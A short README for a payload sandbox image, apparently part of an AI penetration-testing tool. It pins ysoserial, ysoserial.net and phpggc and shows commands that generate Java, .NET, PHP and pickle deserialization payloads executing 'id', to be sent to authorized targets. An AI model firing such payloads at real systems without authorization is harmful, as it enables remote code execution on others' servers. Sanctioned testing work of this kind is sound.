# Payload & Artifact Sandbox Image

Build context requires three upstream archives under `vendor/` (SHA-256 pinned below):

| File | Upstream URL | SHA-256 |
| --- | --- | --- |
| `vendor/ysoserial-all.jar` | https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar | `2c9bddd6a1a4ec66c1078ea97dacb61eb66d1c41aec7b6d21e3c72214ce170f1` |
| `vendor/ysoserial-net.zip` | https://github.com/pwntester/ysoserial.net/releases/download/v1.36/ysoserial-1dba9c4416ba6e79b6b262b758fa75e2ee9008e9.zip | `7d109bc2f025a1caceb0c9deceb91d75c893bccf8d61dd9d3ede10dbe16f2d71` |
| `vendor/phpggc/` | https://github.com/ambionics/phpggc/tree/c02234b761018c60746fcf975961c04a89ab7377 | (unpacked source tree of commit `c02234b761018c60746fcf975961c04a89ab7377`) |

Build:

```bash
./scripts/fetch-sandbox-vendor.sh
docker build -t aipentest/sandbox:payload docker/sandbox
```

Inside `sandbox_exec` (`--network none`, non-root, read-only rootfs), generate files into `/workspace`:

```bash
ysoserial CommonsCollections6 'id' > payload-java.bin
ysoserial-net -f BinaryFormatter -g TypeConfuseDelegate -c "id" -o raw > payload-net.bin
phpggc Symfony/RCE1 system id > payload-php.bin
pickle-payload --cmd "id" > payload-pickle.bin
```

Then send them to authorized targets via `probe` / `probe_batch` / `probe_race` / `verify_spec` using `workspace_path` (or `body_base64`) and an explicit `content_type`.
